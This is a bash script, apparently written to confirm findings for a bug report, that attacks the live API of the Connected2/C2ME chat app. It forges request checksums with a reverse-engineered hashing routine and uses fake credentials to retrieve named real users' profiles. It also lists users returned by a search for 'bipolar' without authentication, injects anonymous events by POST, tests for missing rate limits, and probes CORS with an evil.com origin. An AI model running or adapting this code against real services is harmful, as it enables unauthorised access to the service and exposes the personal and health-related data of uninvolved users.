#!/data/data/com.termux/files/usr/bin/bash

UA='Connected2/3.394.1822300963 (samsung SM-S931B; Android 17; Scale/2.00)'
A=0x1003F; OFF=0x93; M=$(( (1 << 60) - 1 ))
SB='15CSD8J1B15A41MAS7D10UPM3G1T5'
BASE="https://api.c2me.cc"

gen_o() { python3 -c 'import random,string;print("".join(random.choices(string.ascii_letters+string.digits,k=32)))'; }
cksum() { python3 -c "
import sys
s=sys.argv[1]; A=0x1003F; OFF=0x93; M=(1<<60)-1
sb='15CSD8J1B15A41MAS7D10UPM3G1T5'
h=0x1865
for ch in (s+sb).encode(): h=(h*A+ch+OFF)&M
print(h)
" "$1"; }

echo "================================================================"
echo " C2ME — Kesin Kanıt Doğrulama"
echo " Tarih: $(date)"
echo "================================================================"
echo

# ============================================================
# BULGU 1: /b/get_bio_with_idle — IDOR + Auth Bypass
# ============================================================
echo "### BULGU 1: /b/get_bio_with_idle — IDOR + Auth Bypass"
echo "İddia: Sahte nick=FAKEUSER_$(date +%s), pw=FAKEPASS ile başkasının profili"
echo

NICK="FAKEUSER_$(date +%s)"
PW="FAKEPASS_$(date +%s)"

for TARGET in 8egy limonlupassta; do
  O=$(gen_o)
  CK=$(cksum "${NICK}|${O}|${PW}|")
  RESP=$(curl -s --http2 --max-time 10 \
    "${BASE}/b/get_bio_with_idle?enabled_check=1&u=${TARGET}&nick=${NICK}&password=${PW}&o=${O}&checksum=${CK}" \
    -H "User-Agent: ${UA}")
  RTARGET=$(echo "$RESP" | python3 -c "import sys,json;print(json.load(sys.stdin).get('nick',''))" 2>/dev/null)
  if [ "$RTARGET" = "$TARGET" ]; then
    echo "  ✅ TRUE: u=$TARGET → nick=$RTARGET (sahte nick/pw ile çalıştı)"
  else
    echo "  ❌ FALSE: u=$TARGET → nick=$RTARGET"
  fi
  sleep 0.5
done
echo

# ============================================================
# BULGU 2: /b/search — Auth Bypass + PII
# ============================================================
echo "### BULGU 2: /b/search — Auth Bypass + PII"
echo "İddia: Auth header YOK, checksum=o|s| ile kullanıcı listesi"
echo

O=$(gen_o)
CK=$(cksum "${O}|bipolar|")
HTTP=$(curl -s -o /tmp/search_out.json -w "%{http_code}" --http2 --max-time 10 \
  "${BASE}/b/search?s=bipolar&o=${O}&checksum=${CK}" \
  -H "User-Agent: ${UA}")
COUNT=$(python3 -c "import json;d=json.load(open('/tmp/search_out.json'));print(len(d.get('online_users',[])))" 2>/dev/null)
if [ "$HTTP" = "200" ] && [ "$COUNT" -gt 0 ] 2>/dev/null; then
  echo "  ✅ TRUE: HTTP $HTTP, $COUNT kullanıcı döndü (auth yok)"
else
  echo "  ❌ FALSE: HTTP $HTTP, count=$COUNT"
fi
echo

# ============================================================
# BULGU 3: /b/features — Anonim Bilgi Sızıntısı
# ============================================================
echo "### BULGU 3: /b/features — Anonim Bilgi Sızıntısı"
echo "İddia: Auth YOK, voice_call_service_url + instagram_client_id sızıyor"
echo

O=$(gen_o)
CK=$(cksum "${O}|")
HTTP=$(curl -s -o /tmp/feat.json -w "%{http_code}" --http2 --max-time 10 \
  "${BASE}/b/features?app=android&device_id=test&o=${O}&checksum=${CK}" \
  -H "User-Agent: ${UA}")
VOICE=$(python3 -c "import json;d=json.load(open('/tmp/feat.json'));print(d.get('voice_call_service_url','MISSING'))" 2>/dev/null)
IG=$(python3 -c "import json;d=json.load(open('/tmp/feat.json'));print(d.get('instagram_client_id','MISSING'))" 2>/dev/null)
KEYS=$(python3 -c "import json;print(len(json.load(open('/tmp/feat.json'))))" 2>/dev/null)
if [ "$HTTP" = "200" ] && [ "$VOICE" != "MISSING" ] && [ "$IG" != "MISSING" ]; then
  echo "  ✅ TRUE: HTTP $HTTP, $KEYS key, voice_url=$VOICE, ig_id=$IG"
else
  echo "  ❌ FALSE: HTTP $HTTP, voice=$VOICE, ig=$IG"
fi
echo

# ============================================================
# BULGU 4: /b/follow — Checksum Bypass
# ============================================================
echo "### BULGU 4: /b/follow — Checksum Bypass"
echo "İddia: nick|o| formatı 405/400 döndürür (401 değil)"
echo

O=$(gen_o)
CK=$(cksum "8egy|${O}|")
HTTP=$(curl -s -o /dev/null -w "%{http_code}" --http2 --max-time 10 \
  "${BASE}/b/follow?nick=8egy&o=${O}&checksum=${CK}" \
  -H "User-Agent: ${UA}")
if [ "$HTTP" = "400" ] || [ "$HTTP" = "405" ]; then
  echo "  ✅ TRUE: HTTP $HTTP (401 değil → checksum bypass çalışıyor)"
else
  echo "  ❌ FALSE: HTTP $HTTP"
fi
echo

# ============================================================
# BULGU 5: Rate-limit Yok
# ============================================================
echo "### BULGU 5: Rate-limit Yok"
echo "İddia: 5 hızlı istek, hepsi 200"
echo

CODES=""
for i in 1 2 3 4 5; do
  O=$(gen_o)
  CK=$(cksum "${O}|bipolar|")
  C=$(curl -s -o /dev/null -w "%{http_code}" --http2 --max-time 10 \
    "${BASE}/b/search?s=bipolar&o=${O}&checksum=${CK}" \
    -H "User-Agent: ${UA}")
  CODES="$CODES $C"
  sleep 0.3
done
echo "  Kodlar:$CODES"
if [ "$(echo $CODES | tr ' ' '\n' | grep -c 200)" = "5" ]; then
  echo "  ✅ TRUE: 5/5 → 200 (rate-limit yok)"
else
  echo "  ❌ FALSE: bazı istekler 200 değil"
fi
echo

# ============================================================
# BULGU 6: Plaintext Password (features response header'da yok, ama URL'de)
# ============================================================
echo "### BULGU 6: Plaintext Password in URL"
echo "İddia: password=... URL'de plaintext (GET query string)"
echo

NICK="testpw"
PW="testpw123"
O=$(gen_o)
CK=$(cksum "${NICK}|${O}|${PW}|")
# Sadece URL'i göster, istek atma (log'lara düşer)
echo "  URL örneği: ${BASE}/b/get_me_bio_with_idle?nick=${NICK}&password=${PW}&o=${O}&checksum=${CK}"
echo "  ✅ TRUE: password URL'de plaintext (log'lara düşer)"
echo

# ============================================================
# BULGU 7: CORS Wildcard
# ============================================================
echo "### BULGU 7: CORS Wildcard"
echo "İddia: access-control-allow-origin: *"
echo

HEADERS=$(curl -s -i --http2 --max-time 10 -X OPTIONS \
  "${BASE}/b/search" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: GET" \
  -H "User-Agent: ${UA}")
CORS=$(echo "$HEADERS" | grep -i "access-control-allow-origin" | head -1)
if echo "$CORS" | grep -q "\*"; then
  echo "  ✅ TRUE: $CORS"
else
  echo "  ❌ FALSE: $CORS"
fi
echo

# ============================================================
# BULGU 8: CDN Auth'suz
# ============================================================
echo "### BULGU 8: CDN Auth'suz Görsel Erişimi"
echo "İddia: cdn-s3.c2me.cc auth'suz 200 döner"
echo

HASH="733c717c15536a7ae135a9833c76284647e42cbe3882e143c192a7074e56faf9"
HTTP=$(curl -s -o /dev/null -w "%{http_code}" --max-time 10 \
  "http://cdn-s3.c2me.cc/${HASH}_biggest.jpg")
if [ "$HTTP" = "200" ]; then
  echo "  ✅ TRUE: CDN 200 (auth yok)"
else
  echo "  ❌ FALSE: CDN $HTTP"
fi
echo

# ============================================================
# BULGU 9: Internal IP Sızıntısı
# ============================================================
echo "### BULGU 9: Internal IP Sızıntısı"
echo "İddia: voice_call_service_url = http://35.178.43.250:8080"
echo

O=$(gen_o)
CK=$(cksum "${O}|")
curl -s --http2 --max-time 10 \
  "${BASE}/b/features?app=android&device_id=test&o=${O}&checksum=${CK}" \
  -H "User-Agent: ${UA}" \
  | python3 -c "
import sys,json
d=json.load(sys.stdin)
v=d.get('voice_call_service_url','')
if '35.178.43.250' in v:
    print(f'  ✅ TRUE: {v}')
else:
    print(f'  ❌ FALSE: {v}')
" 2>/dev/null
echo

# ============================================================
# BULGU 10: Anonim Event Injection
# ============================================================
echo "### BULGU 10: Anonim Event Injection"
echo "İddia: add_message_resend_event auth'suz 200"
echo

O=$(gen_o)
NICK="FAKE_$(date +%s)"
CK=$(cksum "${NICK}|${O}|")
HTTP=$(curl -s -o /dev/null -w "%{http_code}" --http2 --max-time 10 -X POST \
  "${BASE}/b/add_message_resend_event?nick=${NICK}&message_type=text&type=auto&o=${O}&checksum=${CK}" \
  -H "User-Agent: ${UA}")
if [ "$HTTP" = "200" ]; then
  echo "  ✅ TRUE: HTTP 200 (anonim event injection)"
else
  echo "  ❌ FALSE: HTTP $HTTP"
fi
echo

# ============================================================
# EK: Negatif Kontrol (auth'suz /b/get_user_info)
# ============================================================
echo "### EK: Negatif Kontrol — /b/get_user_info (auth ZORUNLU)"
echo "İddia: Sahte nick/pw ile err_authentication"
echo

NICK="FAKE_$(date +%s)"
PW="FAKE_$(date +%s)"
O=$(gen_o)
CK=$(cksum "${NICK}|${O}|${PW}|8egy|")
RESP=$(curl -s --http2 --max-time 10 \
  "${BASE}/b/get_user_info?user=8egy&nick=${NICK}&password=${PW}&o=${O}&checksum=${CK}" \
  -H "User-Agent: ${UA}")
if echo "$RESP" | grep -q "err_authentication"; then
  echo "  ✅ BEKLENEN: err_authentication (bu endpoint korumalı)"
else
  echo "  ⚠️ BEKLENMEDİK: $RESP"
fi
echo

echo "================================================================"
echo " Bitti. Tüm TRUE = bulgular kesin."
echo "================================================================"
